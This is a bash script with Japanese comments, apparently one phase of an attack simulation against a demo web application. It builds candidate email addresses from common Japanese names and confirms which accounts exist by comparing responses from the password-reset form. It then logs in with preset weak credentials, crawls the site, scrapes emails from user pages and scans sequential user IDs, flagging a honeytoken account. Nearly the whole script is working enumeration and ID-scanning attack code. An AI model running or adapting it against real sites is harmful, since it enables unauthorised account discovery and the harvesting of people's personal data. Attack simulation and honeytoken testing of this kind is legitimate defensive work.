#!/bin/bash
# フェーズ1: ユーザー列挙
# Step1: 企業ドメインとよくある氏名のパターンからメールアドレス候補リストを生成する
#         → 実際の攻撃者は「名前.苗字@ドメイン」のような規則性を利用して候補を大量生成する
# Step2: /forgot-password のレスポンス差分でメールアドレスの存在を未認証で確認（ユーザー列挙脆弱性）
#         存在する → "パスワードリセットリンクをメールで送信しました。"
#         存在しない → "そのメールアドレスのアカウントは見つかりませんでした。"
# Step3〜: ログイン後クロール＋連番スキャンでユーザー詳細を収集

source "$(dirname "$0")/common.sh"

log "=== ユーザー列挙 ==="

# -----------------------------------------------------------------------
# Step1: 企業メールアドレスのパターン推測で候補リストを生成
# -----------------------------------------------------------------------
# 攻撃者は偵察フェーズ（00_recon.sh）で取得したドメイン情報と、
# 日本でよくある姓名の組み合わせで候補リストを生成する。
# 名前+苗字のパターンは LinkedIn / 社員名簿の漏えい / OSINT などで裏付けされることも多い。
log "Step1: よくある氏名の組み合わせからメールアドレス候補リストを生成..."
DOMAIN="email.demo.nrkk.technology"
FIRST_NAMES=(taro hanako jiro saburo yuki kenji nanako shiro goro toko)
LAST_NAMES=(yamada tanaka suzuki sato watanabe ito nakamura kobayashi kato matsumoto)

> /tmp/email_candidates.txt
for first in "${FIRST_NAMES[@]}"; do
    for last in "${LAST_NAMES[@]}"; do
        echo "${first}.${last}@${DOMAIN}" >> /tmp/email_candidates.txt
    done
done
# 管理者・一般的なアカウントも候補に追加
echo "admin@${DOMAIN}"   >> /tmp/email_candidates.txt
echo "info@${DOMAIN}"    >> /tmp/email_candidates.txt
echo "test@example.com"  >> /tmp/email_candidates.txt

TOTAL_CANDIDATES=$(wc -l < /tmp/email_candidates.txt)
ok "候補リスト生成: ${TOTAL_CANDIDATES} 件"
sleep_delay

# -----------------------------------------------------------------------
# Step2: パスワードリセットフォームでメールアドレスの存在確認（未認証・ユーザー列挙脆弱性）
# -----------------------------------------------------------------------
log "Step2: /forgot-password のレスポンス差分でメールアドレスを列挙（未認証）..."
FOUND_EMAILS=()

while IFS= read -r email; do
    RESET_CSRF=$(curl -s -c "$COOKIE_JAR" -b "$COOKIE_JAR" "$BASE_URL/forgot-password" \
        | grep -oP 'name="_token" value="\K[^"]+' | head -1)
    BODY=$(curl -s -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
        -X POST "$BASE_URL/forgot-password" \
        -H "Referer: $BASE_URL/forgot-password" \
        -d "email=${email}&_token=${RESET_CSRF}")
    if echo "$BODY" | grep -q "送信しました"; then
        ok "存在するアカウント: $email"
        FOUND_EMAILS+=("$email")
        echo "$email" >> /tmp/found_emails.txt
    fi
    sleep 0.3
done < /tmp/email_candidates.txt

ok "列挙完了: ${#FOUND_EMAILS[@]} 件のアカウントを発見"
# FOUND_EMAILS は上記ループで /tmp/found_emails.txt に追記済みだが、
# 後続スクリプトのために重複排除して保存し直す
sort -u /tmp/found_emails.txt -o /tmp/found_emails.txt
sleep_delay

# Step3: ログインして認証済みクロールでユーザーURLを発見
CREDS="${ATTACKER_CREDS:-hanako.tanaka@email.demo.nrkk.technology:qwerty}"
EMAIL=$(echo "$CREDS" | cut -d: -f1)
PASS=$(echo "$CREDS" | cut -d: -f2-)
log "Step3: ログインしてサイトをクロール..."
STATUS=$(login "$EMAIL" "$PASS")
ok "ログイン: HTTP $STATUS"
sleep_delay

crawl_site

# クロール結果からユーザー関連URLを発見
log "Step4: クロール結果からユーザー関連URLを抽出..."
USER_PATHS=$(find_urls_matching "/users")
if [ -n "$USER_PATHS" ]; then
    ok "ユーザー関連URL発見:"
    echo "$USER_PATHS"
fi
sleep_delay

# Step5: ユーザー一覧が存在すればメールアドレスを収集
for path in $(echo "$USER_PATHS" | grep -E '^/users$'); do
    log "ユーザー一覧を取得: $path"
    BODY=$(get "$path")
    EMAILS=$(echo "$BODY" | grep -oP '[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}' | sort -u)
    if [ -n "$EMAILS" ]; then
        ok "発見したメールアドレス:"
        echo "$EMAILS"
        echo "$EMAILS" > /tmp/found_emails.txt
    fi
done
sleep_delay

# Step6: IDを連番で総当たり（クロールで発見したユーザー系パスを元に）
log "Step6: ID連番スキャン（/users/{id} パターン）..."
FOUND_USERS=()
for i in $(seq 1 20); do
    CODE=$(curl -s -o /dev/null -w "%{http_code}" \
        -c "$COOKIE_JAR" -b "$COOKIE_JAR" "$BASE_URL/users/$i")
    if [ "$CODE" = "200" ]; then
        BODY=$(get "/users/$i")
        NAME=$(echo "$BODY" | grep -oP '<h[123][^>]*>\K[^<]+' | head -1 | xargs)
        EMAIL_FOUND=$(echo "$BODY" | grep -oP '[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}' | head -1)
        ok "ユーザー発見: id=$i name='$NAME' email='$EMAIL_FOUND'"
        FOUND_USERS+=("$i:$EMAIL_FOUND")
        if echo "$EMAIL_FOUND" | grep -qi "admin@example\.com"; then
            warn "!!! ハニートークン発見: admin@example.com (id=$i) !!!"
        fi
    fi
    sleep 0.2
done

log "列挙完了: ${#FOUND_USERS[@]} ユーザー発見"
printf '%s\n' "${FOUND_USERS[@]}" > /tmp/found_users.txt
ok "ユーザー情報を /tmp/found_users.txt に保存"
